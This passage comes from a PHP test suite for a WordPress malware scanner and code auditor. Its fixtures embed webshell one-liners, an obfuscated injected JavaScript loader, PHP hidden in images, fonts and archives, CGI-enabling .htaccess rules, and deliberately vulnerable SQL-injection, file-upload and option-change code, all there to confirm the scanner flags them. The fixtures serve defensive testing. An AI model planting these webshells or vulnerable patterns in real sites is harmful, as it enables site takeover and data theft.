    'JS-DECODED-EXEC' => 'wp-content/uploads/skim.js', 'JS-HIDDEN-REDIRECT' => 'wp-content/themes/t2/js/s.js', 'DB-APP-PASSWORD-RECENT' => 'db:wp_usermeta/user_id=2/application_password/0',
    'DB-APP-PASSWORD' => 'db:wp_usermeta/user_id=3/application_password/0', 'DB-ADMIN-SESSIONS-MANY' => 'db:wp_usermeta/user_id=1/session_tokens', 'DB-ADMIN-EMAIL-DOMAIN' => 'db:wp_users/2',
    'DB-POSTMETA-PAYLOAD' => 'db:wp_postmeta/1', 'DB-COMMENT-PAYLOAD' => 'db:wp_comments/1', 'DB-SPAM-CONTENT' => 'db:wp_posts', 'DB-HIDDEN-LINKS' => 'db:wp_posts', 'DB-SPAM-JAPANESE' => 'db:wp_posts',
    'VULN-KNOWN' => 'wp-content/plugins/member',
];
foreach ($expects2 as $rule => $path) {
    check("reports {$rule} at {$path}", isset($found2[$rule][$path]));
}
$sev = function (string $rule, string $path) use ($found2) {
    return isset($found2[$rule][$path]) ? $found2[$rule][$path]->severity : null;
};
check('trailing eval is critical', $sev('CFG-WPCONFIG-TRAILING-CODE', 'wp-config.php') === 'critical');
check('auto-login in uploads is critical', $sev('BEH-AUTO-LOGIN', 'wp-content/uploads/login.php') === 'critical');
check('auto-login in unverifiable plugin is low', $sev('BEH-AUTO-LOGIN', 'wp-content/plugins/member/member.php') === 'low');
check('auto-login in extra file of verifiable plugin is critical', $sev('BEH-AUTO-LOGIN', 'wp-content/plugins/ref/extra.php') === 'critical');
check('verified core file is not analyzed', !isset($found2['BEH-AUTO-LOGIN']['wp-includes/user.php']));
check('js in unverifiable theme is medium', $sev('JS-HIDDEN-REDIRECT', 'wp-content/themes/t2/js/s.js') === 'medium');
check('js in uploads is high', $sev('JS-DECODED-EXEC', 'wp-content/uploads/skim.js') === 'high');
check('recent admin app password is high', $sev('DB-APP-PASSWORD-RECENT', 'db:wp_usermeta/user_id=2/application_password/0') === 'high');
check('other user app password is low', $sev('DB-APP-PASSWORD', 'db:wp_usermeta/user_id=3/application_password/0') === 'low');
check('stored script analyzed', isset($found2['JS-DECODED-EXEC']['db:wp_options/stored_js']));
check('autoload is noted', strpos($found2['DB-OPTION-PAYLOAD']['db:wp_options/evil_widget']->title, 'Autoloaded') === 0);
check('page builder script in postmeta is quiet', !isset($found2['DB-POSTMETA-PAYLOAD']['db:wp_postmeta/2']));
check('spam comment skipped', !isset($found2['DB-COMMENT-PAYLOAD']['db:wp_comments/2']));
check('pending comment is low', $sev('DB-COMMENT-PAYLOAD', 'db:wp_comments/3') === 'low');
check('own admin email is quiet', !isset($found2['DB-ADMIN-EMAIL-DOMAIN']['db:wp_users/1']));
check('subscriber email is quiet', !isset($found2['DB-ADMIN-EMAIL-DOMAIN']['db:wp_users/3']));
check('draft spam not counted', strpos($found2['DB-SPAM-CONTENT']['db:wp_posts']->evidence, '3 posts') === 0);
check('own hidden link not counted', strpos($found2['DB-HIDDEN-LINKS']['db:wp_posts']->evidence, '1 post,') === 0);
$secretDump = json_encode($report2->toArray('info'));
check('secrets never reach the report', strpos($secretDump, 'SECRET-') === false);
$vuln = $found2['VULN-KNOWN']['wp-content/plugins/member'];
check('vulnerable plugin is at most medium', $vuln->severity === 'medium');
check('only in-range CVEs counted', strpos($vuln->evidence, 'CVE-2026-1') !== false && strpos($vuln->evidence, 'CVE-2026-2') === false && strpos($vuln->evidence, 'CVE-2026-5') === false);
check('fixed version shown', strpos($vuln->why, 'Update to 1.6') === 0);
check('core vulnerability checked', $sev('VULN-KNOWN', 'wp-includes/version.php') === 'low');
check('informational entries ignored', !isset($found2['VULN-KNOWN']['wp-content/plugins/ref']));
check('timeline records since', $report2->since === '2020-01-01');
check('timeline lists flagged code', in_array('wp-content/uploads/login.php', array_column($report2->timeline, 'path'), true));
check('timeline excludes verified files', !in_array('wp-includes/user.php', array_column($report2->timeline, 'path'), true));

$reportNoKey = (new Scanner($client2, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), null, new VulnerabilityFeed($site2 . '-empty', null)))->scan(Site::detect($site2), null);
check('no API key is reported, not a gap', strpos($reportNoKey->stats['vulnerabilities'], 'WORDFENCE_API_KEY') !== false && strpos(implode(' ', $reportNoKey->gaps), 'WORDFENCE') === false);

$futureRun = (new Scanner($client2, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), null, null, time() + 86400))->scan(Site::detect($site2), null);
check('timeline honors since', $futureRun->timeline === []);

$noRef = new FailingClient();
$noRefReport = (new Scanner($noRef, Indicators::load(dirname(__DIR__) . '/rules/indicators.json')))->scan(Site::detect($site2), null);
$noRefFound = [];
foreach ($noRefReport->findings() as $finding) {
    $noRefFound[$finding->rule][$finding->path] = $finding->severity;
}
check('core is not critical when checksums are unavailable', ($noRefFound['BEH-AUTO-LOGIN']['wp-includes/user.php'] ?? null) === 'low');

removeTree($site2);
removeTree($feedDir);
unlink($db2);

// Levels, archives, weak signals, exposed files, YARA, and the code audit
$ndsw = ';;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=["ion","index","GET"];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4;if(O===G)break;else y["push"](y["shift"]());}catch(n){y["push"](y["shift"]());}}}(V,0x301f5));var ndsw=true;};';
$normalJs = '(function($){' . str_repeat('$(".a").on("click",function(){return false;});', 8) . '})(jQuery)';
$appended = $jsRules($normalJs . $ndsw);
check('js appended block detected', in_array('JS-APPENDED-CODE', $appended, true) && in_array('JS-STRING-ARRAY', $appended, true));
check('js word list alone is not called appended', in_array('JS-STRING-ARRAY', $jsRules($ndsw), true) && !in_array('JS-APPENDED-CODE', $jsRules($ndsw), true));
check('js normal script is quiet', $jsRules($normalJs) === []);
check('js load guard alone is quiet', $jsRules($normalJs . ';if(typeof foo==="undefined"){var foo=1;}') === []);
check('js word list in php detected', in_array('JS-STRING-ARRAY', rules((new JsAnalyzer())->embedded('<?php ?><script>' . $ndsw . '</script>')), true));
check('js code from cookie detected', in_array('JS-DECODED-EXEC', $jsRules('eval(decodeURIComponent(document.cookie));'), true));

$own = '<?php $c = file_get_contents("https://example.invalid/raw/x"); $h = fopen("wp-engine.php","w"); fwrite($h,$c);';
check('self-replacing script detected', severityOf($analyzer->analyze($own, 'wp-content/plugins/x/wp-engine.php'), 'BEH-SELF-REPLACE') === 'critical');
check('self-replace through __FILE__ detected', in_array('BEH-SELF-REPLACE', rules($analyzer->analyze('<?php $c = file_get_contents("https://example.invalid/x"); file_put_contents(__FILE__, $c);', 'a.php')), true));
check('download to a log beside the script is quiet', !in_array('BEH-SELF-REPLACE', rules($analyzer->analyze('<?php $c = file_get_contents("https://example.invalid/x"); file_put_contents(dirname(__FILE__) . "/data.json", $c); file_put_contents(__FILE__ . ".log", $c);', 'a.php')), true));
check('hidden settings page detected', severityOf($analyzer->analyze('<?php add_options_page("M","M","manage_options","mplugin","cb"); remove_submenu_page("options-general.php","mplugin");'), 'BEH-HIDE-MENU') === 'medium');
check('removing another menu is quiet', !in_array('BEH-HIDE-MENU', rules($analyzer->analyze('<?php add_menu_page("J","J","read","jet","cb"); remove_submenu_page("jet","jet"); remove_submenu_page("tools.php","other");')), true));

check('instant meta refresh found', ConfigAuditor::instantRedirect('<html><meta http-equiv="refresh" content="0;URL=http://bad.invalid/?c=1"/></html>') === 'http://bad.invalid/?c=1');
check('instant script redirect found', ConfigAuditor::instantRedirect('<script>window.location.href = "https://bad.invalid/";</script>') === 'https://bad.invalid/');
check('slow, relative, and noscript refreshes are ignored', ConfigAuditor::instantRedirect('<meta http-equiv="refresh" content="30;url=https://a.invalid/"><meta http-equiv="refresh" content="0;url=/home"><noscript><meta http-equiv="refresh" content="0;url=https://a.invalid/"></noscript>') === null);
check('redirect on click is ignored', ConfigAuditor::instantRedirect('<script>function go(){ location.href = "https://a.invalid/"; }</script>') === null);

$weak = new WeakSignalAnalyzer();
$weakHits = $weak->php('<?php @error_reporting(0); set_time_limit(0); if (ini_get("disable_functions")) { chmod($f, 0777); } $u = "http://203.0.113.9/x";');
check('weak signals combine to medium at most', severityOf($weakHits, 'WEAK-COMBINED') === 'medium' && array_diff(array_column($weakHits, 'severity'), ['low', 'medium']) === []);
check('weak signals ignore comments and local addresses', $weak->php("<?php // http://203.0.113.9/x chmod(\$f, 0777)\n\$a = 'http://127.0.0.1/';") === []);

$pieces = tempnam(sys_get_temp_dir(), 'wpt');
file_put_contents($pieces, "<?php\n" . str_repeat("\$a = 1;\n", 4000) . "eval(\$_POST['x']);\n");
$seenLine = null;
$count = 0;
foreach (Util::windows($pieces, 1000000, 8192, 1024) as $piece) {
    $count++;
    check('large file pieces keep PHP state', $piece['php'] === ($count > 1));
    $at = strpos($piece['data'], 'eval');
    if ($at !== false) {
        $seenLine = $piece['line'] + substr_count($piece['data'], "\n", 0, $at) + 1;
    }
}
check('large files are read in pieces with correct lines', $count > 3 && $seenLine === 4002);
unlink($pieces);

$site3 = sys_get_temp_dir() . '/wpavscan-test3-' . getmypid();
$shell = '<?php eval($_POST["x"]);';
put($site3, 'wp-includes/version.php', "<?php\n\$wp_version = '7.1';\n");
put($site3, 'wp-config.php', "<?php\ndefine('DB_PASSWORD', 'SECRET-DB'); define('WP_HOME', 'https://www.mysite.example');\nrequire_once ABSPATH . 'wp-settings.php';\n");
put($site3, 'wp-config.php.bak', "<?php\ndefine('DB_PASSWORD', 'SECRET-DB');\n");
put($site3, 'wp-config-old.php', "<?php\ndefine('DB_PASSWORD', 'SECRET-DB');\n");
put($site3, 'wp-content/debug.log', "PHP Notice: SECRET-LOG\n");
put($site3, 'backup.sql', "CREATE TABLE wp_users (id int);\nINSERT INTO wp_users VALUES (1, 'SECRET-SQL');\n");
put($site3, 'private/dump.sql', "CREATE TABLE wp_users (id int);\n");
put($site3, 'private/.htaccess', "Require all denied\n");
put($site3, 'wp-content/plugins/tiny/schema.sql', "CREATE TABLE tiny (id int);\n");
put($site3, 'installer-log.txt', "DUPLICATOR-LITE: INSTALL-LOG\n");
put($site3, 'searchreplacedb2.php', "<?php /* Safe Search and Replace on Database, by interconnect/it */\n");
put($site3, 'emergency.php', "<?php require 'wp-load.php'; update_user_meta(1, 'x', wp_hash_password(\$p));\n");
put($site3, 'go/index.html', '<meta http-equiv="refresh" content="0;url=https://bad.invalid/">');
put($site3, 'go/own.html', '<meta http-equiv="refresh" content="0;url=https://mysite.example/shop">');
put($site3, '.htaccess', "RewriteRule ^us/products-.*-(\\d+).htm\$ customn/index\\.php?id=\$1&%{QUERY_STRING} [L]\nRewriteRule ^.*(sitemap\\.xml)\$ indexing/\$1 [L]\nRewriteRule ^(en|fr)/(.*)\$ /wp-content/plugins/translate/t.php?glang=\$1&gurl=\$2 [L]\nRewriteRule . /index.php [L]\n");
put($site3, 'wp-content/plugins/wp-core-x9-module/core.php', "<?php\n/*\nPlugin Name: Wordpress Core Module\nAuthor: Wordpress\nAuthor URI: https://wordpress.org/\n*/\nadd_action('init', 'x');\n");
put($site3, 'wp-content/plugins/tiny/tiny.php', "<?php\n/*\nPlugin Name: WP Core Web Vitals\nAuthor: Someone\n*/\nfunction tiny_login(\$user) { wp_set_auth_cookie(\$user); }\n");
put($site3, 'wp-content/plugins/tiny/ajax.php', "<?php\nadd_action('wp_ajax_nopriv_tiny', 'tiny_ajax');\nfunction tiny_ajax() { check_ajax_referer('t'); update_option(\$_POST['name'], \$_POST['value']); }\n");
put($site3, 'wp-content/plugins/tiny/big.php', "<?php\n" . str_repeat("\$a = 'filler filler filler filler';\n", 160000) . $shell);
if (class_exists('ZipArchive')) {
    $zip = new \ZipArchive();
    $zip->open($site3 . '/wp-content/plugins/tiny/log.zip', \ZipArchive::CREATE);
    $zip->addFromString('../inc/log.php', $shell);
    $zip->addFromString('inner.zip', 'PK');
    $zip->close();
}
$tar = function (string $name, string $data): string {
    $header = str_pad($name, 100, "\0") . str_pad('0000644', 8, "\0") . str_repeat("0000000\0", 2) . sprintf("%011o\0", strlen($data)) . str_repeat('0', 11) . "\0" . '        0' . str_repeat("\0", 100) . "ustar\00000";
    return str_pad($header, 512, "\0") . str_pad($data, 512, "\0");
};
file_put_contents($site3 . '/wp-content/plugins/tiny/old.tar.gz', gzencode($tar('a.txt', 'hello') . $tar('b.php', $shell) . str_repeat("\0", 1024)));

$client3 = new FakeClient();
$client3->coreFiles = ['wp-includes/version.php' => ['md5' => [md5_file($site3 . '/wp-includes/version.php')]]];
$scan3 = function (int $level, bool $audit = false, ?YaraScanner $yara = null, $progress = null) use ($site3, $client3): Report {
    $options = new Options();
    $options->level = $level;
    $options->audit = $audit;
    $options->yara = $yara;
    return (new Scanner($client3, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), $progress, null, null, $options))->scan(Site::detect($site3), null);
};
$index = function (Report $report): array {
    $out = [];
    foreach ($report->findings() as $finding) {
        $out[$finding->rule][$finding->path] = $finding->severity;
    }
    return $out;
};
$one = $index($scan3(1));
foreach (['EXP-CONFIG-BACKUP' => 'wp-config.php.bak', 'EXP-DEBUG-LOG' => 'wp-content/debug.log', 'EXP-SQL-DUMP' => 'backup.sql', 'EXP-DUPLICATOR' => 'installer-log.txt',
    'EXP-SEARCH-REPLACE' => 'searchreplacedb2.php', 'EXP-EMERGENCY-RESET' => 'emergency.php', 'CFG-HTML-REDIRECT' => 'go/index.html', 'INV-FAKE-CORE-PLUGIN' => 'wp-content/plugins/wp-core-x9-module/core.php'] as $rule => $path) {
    check("reports {$rule} at {$path}", isset($one[$rule][$path]));
}
check('config copy that runs as PHP is not exposed', !isset($one['EXP-CONFIG-BACKUP']['wp-config-old.php']));
check('dump behind an .htaccess block is low', ($one['EXP-SQL-DUMP']['private/dump.sql'] ?? null) === 'low');
check('plugin table definition is quiet', !isset($one['EXP-SQL-DUMP']['wp-content/plugins/tiny/schema.sql']));
check('redirect to the own site is quiet', !isset($one['CFG-HTML-REDIRECT']['go/own.html']));
check('ordinary plugin is not a fake core plugin', !isset($one['INV-FAKE-CORE-PLUGIN']['wp-content/plugins/tiny/tiny.php']));
$report1 = $scan3(1);
$doorways = array_filter($report1->findings(), function ($f) {
    return $f->rule === 'CFG-HTACCESS-DOORWAY';
});
check('only the spam folder rules are doorways', array_column(array_map(function ($f) {
    return ['line' => $f->line, 'severity' => $f->severity];
}, array_values($doorways)), 'severity', 'line') === [1 => 'high', 2 => 'medium']);
check('exposed files never leak their contents', strpos(json_encode($report1->toArray('info')), 'SECRET-') === false);

$two = $index($scan3(2));
$report3 = $scan3(3);
$three = $index($report3);
$tinyMain = 'wp-content/plugins/tiny/tiny.php';
check('level 1 discounts an unverified plugin', ($one['BEH-AUTO-LOGIN'][$tinyMain] ?? null) === 'low');
check('level 2 does not', ($two['BEH-AUTO-LOGIN'][$tinyMain] ?? null) === 'critical' && ($three['BEH-AUTO-LOGIN'][$tinyMain] ?? null) === 'critical');
check('levels 1 and 2 leave archives and large files alone', !isset($one['BEH-CODE-EXEC']['wp-content/plugins/tiny/big.php']) && !isset($two['BEH-CODE-EXEC']['wp-content/plugins/tiny/old.tar.gz!b.php']));
check('level 3 reads large code files', ($three['BEH-CODE-EXEC']['wp-content/plugins/tiny/big.php'] ?? null) === 'critical');
check('level 3 reads tar archives, capped at high', ($three['BEH-CODE-EXEC']['wp-content/plugins/tiny/old.tar.gz!b.php'] ?? null) === 'high');
if (class_exists('ZipArchive')) {
    check('level 3 reads zip archives', ($three['BEH-CODE-EXEC']['wp-content/plugins/tiny/log.zip!../inc/log.php'] ?? null) === 'high');
    check('unread archive contents are a gap', strpos(implode(' ', $report3->gaps), 'nested archive') !== false);
}

// Code audit
$audited = $scan3(1, true);
$auditRules = array_map(function ($f) {
    return $f->rule . ':' . $f->severity;
}, $audited->auditFindings());
check('audit reports the option change', $auditRules === ['VULN-OPTION-CHANGE:high']);
check('audit findings stay out of the normal list and counts', $index($audited) === $one && $audited->counts() === $report1->counts());
check('audit findings are separate in JSON', count($audited->toArray('low')['code_audit']) === 1 && !in_array('VULN-OPTION-CHANGE', array_column($audited->toArray('low')['findings'], 'rule'), true));
$onlyAudit = new Report();
$onlyAudit->site = ['root' => '/x', 'wordpress' => '7.1', 'locale' => 'en_US', 'plugins' => 0, 'themes' => 0];
$onlyAudit->add(new Finding('VULN-X', 'high', Finding::AUDIT, 'x', 'x.php', 1));
check('audit findings do not change the exit code or verdict', $onlyAudit->exitCode('high') === 0 && strpos((new Renderer(false))->text($onlyAudit, 'low'), 'no significant findings') !== false);

$auditCode = function (array $sources) use ($site3): array {
    $files = [];
    foreach ($sources as $name => $code) {
        $abs = $site3 . '/audit-' . $name;
        file_put_contents($abs, "<?php\n" . $code);
        $files['wp-content/plugins/demo/' . $name] = ['abs' => $abs, 'size' => filesize($abs), 'link' => false, 'mtime' => 0, 'ctime' => 0];
    }
    $report = new Report();
    (new CodeAuditor($report))->audit($files);
    foreach ($files as $file) {
        unlink($file['abs']);
    }
    $out = [];
    foreach ($report->auditFindings() as $finding) {
        $out[$finding->rule] = $finding->severity;
    }
    return $out;
};
$public = "add_action('wp_ajax_nopriv_d', 'd'); function d() { global \$wpdb; %s }";
$vulnerable = [
    'sql by concatenation' => ['$wpdb->get_results("SELECT * FROM t WHERE id = " . $_GET["id"]);', 'VULN-SQL-INJECTION'],
    'sql with unquoted esc_sql' => ['$wpdb->query("DELETE FROM t WHERE id = " . esc_sql($_GET["id"]));', 'VULN-SQL-INJECTION'],
    'sql with unslashed quoted value' => ['$s = wp_unslash($_GET["s"]); $wpdb->get_var("SELECT a FROM t WHERE b = \'$s\'");', 'VULN-SQL-INJECTION'],
    'sql inside prepare' => ['$wpdb->query($wpdb->prepare("SELECT a FROM t WHERE b = %d ORDER BY {$_GET["o"]}", 1));', 'VULN-SQL-INJECTION'],
    'sql through sprintf' => ['$wpdb->query(sprintf("SELECT a FROM t WHERE b = %s", $_GET["b"]));', 'VULN-SQL-INJECTION'],
    'file read' => ['$f = sanitize_text_field($_GET["f"]); readfile(ABSPATH . "/" . $f);', 'VULN-FILE-READ'],
    'file delete' => ['unlink(UPLOADS . $_POST["f"]);', 'VULN-FILE-DELETE'],
    'file upload' => ['move_uploaded_file($_FILES["f"]["tmp_name"], UPLOADS . $_FILES["f"]["name"]);', 'VULN-FILE-UPLOAD'],
    'upload with sanitized name only' => ['move_uploaded_file($_FILES["f"]["tmp_name"], UPLOADS . sanitize_file_name($_FILES["f"]["name"]));', 'VULN-FILE-UPLOAD'],
    'option from sanitize_key' => ['update_option(sanitize_key($_POST["o"]), 1);', 'VULN-OPTION-CHANGE'],
    'options in a loop' => ['foreach ($_POST as $k => $v) { update_option($k, $v); }', 'VULN-OPTION-CHANGE'],
];
foreach ($vulnerable as $name => [$code, $rule]) {
    check("audit finds {$name}", ($auditCode(['a.php' => sprintf(str_replace('%s', '%1$s', $public), $code)])[$rule] ?? null) === 'high');
}
$safe = [
    'prepared query' => '$wpdb->query($wpdb->prepare("SELECT a FROM t WHERE b = %s", $_GET["b"]));',
    'cast value' => '$wpdb->query("SELECT a FROM t WHERE b = " . (int) $_GET["b"] . " LIMIT " . absint($_GET["l"]));',
    'quoted esc_sql' => '$wpdb->query("SELECT a FROM t WHERE b = \'" . esc_sql($_GET["b"]) . "\'");',
    'chosen by comparison' => '$o = $_GET["o"] === "asc" ? "ASC" : "DESC"; $wpdb->query("SELECT a FROM t ORDER BY b $o");',
    'allow list' => 'if (in_array($_GET["o"], ["a", "b"], true)) { $wpdb->query("SELECT a FROM t ORDER BY " . $_GET["o"]); }',
    'basename' => 'readfile(UPLOADS . basename($_GET["f"]));',
    'temporary upload file' => 'echo file_get_contents($_FILES["f"]["tmp_name"]);',
    'checked upload' => '$t = wp_check_filetype($_FILES["f"]["name"]); move_uploaded_file($_FILES["f"]["tmp_name"], UPLOADS . $_FILES["f"]["name"]);',
    'prefixed option' => 'echo get_option("demo_" . $_POST["o"]);',
];
foreach ($safe as $name => $code) {
    check("audit is quiet on {$name}", $auditCode(['a.php' => sprintf(str_replace('%s', '%1$s', $public), $code)]) === []);
}
check('audit rates a capability check as low', $auditCode(['a.php' => sprintf(str_replace('%s', '%1$s', $public), 'if (!current_user_can("manage_options")) { die; } unlink($_GET["f"]);')]) === ['VULN-FILE-DELETE' => 'low']);
check('audit follows data and hooks across files', $auditCode([
    'hooks.php' => "class Ctl { function boot() { add_action('wp_ajax_x', [\$this, 'run']); } function run() { \$m = new Model(); \$m->search(Req::fetch('q')); } }",
    'model.php' => "class Model { function search(\$q) { global \$wpdb; return \$wpdb->get_results(\"SELECT a FROM t WHERE b LIKE '%\" . \$q . \"%'\"); } }",
    'req.php' => "class Req { static function fetch(\$k) { return wp_unslash(\$_REQUEST[\$k]); } }",
]) === ['VULN-SQL-INJECTION' => 'high']);
check('audit reads REST parameters', ($auditCode(['a.php' => "register_rest_route('d/v1', '/f', ['methods' => 'GET', 'callback' => 'f', 'permission_callback' => '__return_true']); function f(WP_REST_Request \$r) { readfile(\$r->get_param('p')); }"])['VULN-FILE-READ'] ?? null) === 'high');
check('audit reports a route without permission_callback', ($auditCode(['a.php' => "register_rest_route('d/v1', '/f', ['methods' => 'POST', 'callback' => 'f']); function f() {}"])['VULN-REST-NO-PERMISSION'] ?? null) === 'medium');
check('audit reports a missing permission check', $auditCode(['a.php' => "add_action('wp_ajax_x', 'x'); function x() { delete_option('demo'); }"]) === ['VULN-MISSING-PERMISSION' => 'medium']);

// YARA, with a stand-in program so the test needs no installation
$yaraBin = $site3 . '-bin';
$yaraWork = $site3 . '-work';
mkdir($yaraBin);
$fakeYara = function (string $name, string $body) use ($yaraBin): void {
    file_put_contents($yaraBin . '/' . $name, "#!/bin/sh\n" . $body);
    chmod($yaraBin . '/' . $name, 0755);
};
$bundled = null;
$missing = $scan3(1, false, new YaraScanner($bundled, $yaraWork, $yaraBin));
check('missing YARA is a gap', strpos(implode(' ', $missing->gaps), 'YARA was requested') !== false);
if (DIRECTORY_SEPARATOR === '/' && function_exists('proc_open')) {
    $fakeYara('yr', "for last; do :; done\nwhile read -r f; do case \"\$f\" in */emergency.php|*/tiny.php) echo \"{\\\"path\\\":\\\"\$f\\\",\\\"rules\\\":[{\\\"identifier\\\":\\\"WEBSHELL_PHP_Generic_Eval\\\"}]}\";; */version.php) echo '{\"path\":\"verified\"}';; esac; done < \"\$last\"\necho '{\"path\":\"/etc/passwd\",\"rules\":[{\"identifier\":\"X\"}]}'\n");
    $yaraReport = $scan3(1, false, new YaraScanner($bundled, $yaraWork, $yaraBin));
    $yaraFound = $index($yaraReport);
    check('YARA matches are reported, lower in a plugin', ($yaraFound['YARA-WEBSHELL_PHP_Generic_Eval'] ?? []) == ['emergency.php' => 'high', 'wp-content/plugins/tiny/tiny.php' => 'medium']);
    $credit = array_values(array_filter($yaraReport->findings(), function ($f) {
        return $f->category === 'yara';
    }))[0]->why;
    check('YARA findings credit the rule author', strpos($credit, 'Arnim Rupp') !== false && strpos($credit, 'DRL 1.1') !== false);
    check('YARA temporary files are removed', array_diff(scandir($yaraWork), ['.', '..']) === []);
    $fakeYara('yr', "echo 'error: bad rule' >&2\nexit 1\n");
    check('YARA failure is a gap', strpos(implode(' ', $scan3(1, false, new YaraScanner($bundled, $yaraWork, $yaraBin))->gaps), 'bad rule') !== false);
}
check('YARA text output is parsed', YaraScanner::parse('Some_Rule /a b/c.php') === [['Some_Rule', '/a b/c.php']] && YaraScanner::parse('warning: x') === []);
check('YARA is not taken from the site or a relative folder', YaraScanner::find('.:bin:' . $yaraBin, realpath(dirname($yaraBin))) === null);

$stream3 = fopen('php://memory', 'w+');
$scan3(1, true, new YaraScanner($bundled, $yaraWork, ''), new Progress($stream3, Progress::PLAIN));
rewind($stream3);
$log3 = (string) stream_get_contents($stream3);
check('optional checks add progress stages', substr_count($log3, 'started') === Progress::STAGES + 2 && strpos($log3, '[8/8]') !== false && strpos($log3, '[9/') === false);

$cli = function (string $arguments) use ($site3, $yaraWork): array {
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg(dirname(__DIR__) . '/bin/wpavscan') . ' scan ' . escapeshellarg($site3) . ' --no-db --no-vulns --offline --format=json --cache-dir=' . escapeshellarg($yaraWork) . ' ' . $arguments . ' 2>&1', $lines, $code);
    return [$code, implode("\n", $lines)];
};
check('invalid level is refused', $cli('--level=4')[0] === 2);
check('conflicting level options are refused', $cli('--level=1 --paranoid')[0] === 2);
check('unreadable YARA rules are refused', $cli('--yara-rules=/nonexistent.yar')[0] === 2);
[, $paranoidJson] = $cli('--paranoid --audit-code');
$paranoidData = json_decode($paranoidJson, true);
check('--paranoid and --audit-code reach the scan', ($paranoidData['stats']['level'] ?? null) === 3 && count($paranoidData['code_audit'] ?? []) === 1);

removeTree($site3);
removeTree($yaraBin);
removeTree($yaraWork);

// Hidden payloads: names of decoders and functions built from known text
$payloads = [
    'str_ireplace name' => ['<?php $f = str_ireplace("y", "", "ybyaysYey6y4y_ydyeycyoyde"); $d = "ZWNobyAxOw=="; eval($f($d));', 'BEH-EVAL-PAYLOAD', 'critical'],
    'nested variable decoders' => ['<?php $r = "st"."r_r"."ot13"; $z = $r("tmvasyngr"); $b = $r("onfr64_qrpbqr"); eval($z($b("eA==")));', 'BEH-EVAL-PAYLOAD', 'critical'],
    'joined variables' => ['<?php $a = "base"; $b = "64_dec"; $f = $a . $b . "ode"; eval($f("eA=="));', 'BEH-EVAL-PAYLOAD', 'critical'],
    'appended name' => ['<?php $f = "gzin"; $f .= "flate"; $x = $f("eA=="); eval($x);', 'BEH-EVAL-PAYLOAD', 'critical'],
    'str_replace command' => ['<?php $f = str_replace("#", "", "s#y#s#t#e#m"); $f("id");', 'BEH-DYNAMIC-CALL', 'high'],
];
foreach ($payloads as $name => [$code, $rule, $severity]) {
    check("resolves {$name}", severityOf($analyzer->analyze($code), $rule) === $severity);
}
$plain = [
    'template eval' => ['<?php $t = str_replace("{x}", "1", "return {x};"); eval($t);', 'BEH-EVAL-PAYLOAD'],
    'formatter in a variable' => ['<?php $f = "number_format"; eval($f(1));', 'BEH-EVAL-PAYLOAD'],
    'decoder name replaced later' => ['<?php $f = "base64_decode"; $f = pick(); eval($f("x"));', 'BEH-EVAL-PAYLOAD'],
    'name from another function' => ['<?php function a() { $f = "base64_decode"; } function b($f) { eval($f("x")); }', 'BEH-EVAL-PAYLOAD'],
    'ordinary replacement' => ['<?php $f = str_replace("-", "_", "my-callback"); $f("id");', 'BEH-DYNAMIC-CALL'],
];
foreach ($plain as $name => [$code, $rule]) {
    check("quiet on {$name}", severityOf($analyzer->analyze($code), $rule) === null);
}
// Without limits, each of these would need gigabytes of memory.
if (function_exists('memory_reset_peak')) {
    memory_reset_peak();
}
$before = memory_get_peak_usage();
$analyzer->analyze('<?php $a = "' . str_repeat('x', 60000) . '"; $b = str_replace("x", $a, $a);' . str_repeat(' $a = $a . $a;', 200));
$many = '<?php $a = "' . str_repeat('x', 30000) . '";';
for ($n = 0; $n < 20000; $n++) {
    $many .= " \$v{$n} = \$a . \$a;";
}
$analyzer->analyze($many . ' $c = ' . str_repeat('strrev(', 500) . '"a"' . str_repeat(')', 500) . ';');
check('resolving names has a memory limit', memory_get_peak_usage() - $before < 200 * 1048576);

// PHP under other extensions, server handlers, and scripts in uploads
$hidden = sys_get_temp_dir() . '/wpavscan-hidden-' . bin2hex(random_bytes(4));
mkdir($hidden);
$versionH = "<?php\n\$wp_version = '6.0.1';\n";
$clientH = new FakeClient();
$clientH->coreFiles['wp-includes/version.php'] = ['md5' => [md5($versionH)]];
put($hidden, 'wp-includes/version.php', $versionH);
$jpeg = "\xFF\xD8\xFF\xE0" . str_repeat("\x00\x91<?\x02\x80", 50);
$xmp = "\xFF\xD8\xFF\xE1<?xpacket begin=\"\xEF\xBB\xBF\" id=\"W5M0\"?><x:xmpmeta/><?xpacket end=\"w\"?>";
$shellH = '<?php eval($_POST["x"]);';
$pluginH = 'wp-content/plugins/h/';
put($hidden, $pluginH . 'h.php', "<?php\n/* Plugin Name: H\n * Version: 1.0 */\n");
$badHidden = [
    $pluginH . 'a.css' => ["body{}\n" . $shellH, 'INV-HIDDEN-PHP'],
    $pluginH . 'a.zip' => [$shellH, 'INV-HIDDEN-PHP'],
    $pluginH . 'a.js' => ["var a;\n" . $shellH, 'INV-HIDDEN-PHP'],
    $pluginH . 'a.woff' => ["\x00\x01" . '<?=`$_GET[1]`?>', 'INV-HIDDEN-PHP'],
    $pluginH . 'a.ico' => ["\x00\x00\x01\x00" . '<?=eval($_POST["x"]);?>', 'INV-HIDDEN-PHP'],
    $pluginH . 'a.txt' => ["one\ntwo\n<?eval(\$_POST['x']);", 'INV-HIDDEN-PHP'],
    $pluginH . 'a.png' => ["\x89PNG\r\n" . '<?=system($_GET["c"]);?>', 'INV-POLYGLOT'],
    'wp-content/uploads/s.jpg' => [$jpeg . "\n" . '<?= system($_GET["c"]); ?>' . $jpeg, 'INV-POLYGLOT'],
    'wp-content/uploads/s.txt' => ['<? eval($_POST["x"]);', 'INV-PHP-IN-MEDIA'],
    'wp-content/uploads/ssi.shtml' => ["<html>\n<!--#exec cmd=\"id\" -->", 'INV-SCRIPT-IN-UPLOADS'],
    'wp-content/uploads/b/.htaccess' => ["Options +ExecCGI\nAddHandler cgi-script .alfa\n", 'CFG-HTACCESS-CGI'],
    'wp-content/uploads/c/.htaccess' => ["Options FollowSymLinks ExecCGI\nSetHandler \"cgi-script\"\n", 'CFG-HTACCESS-CGI'],
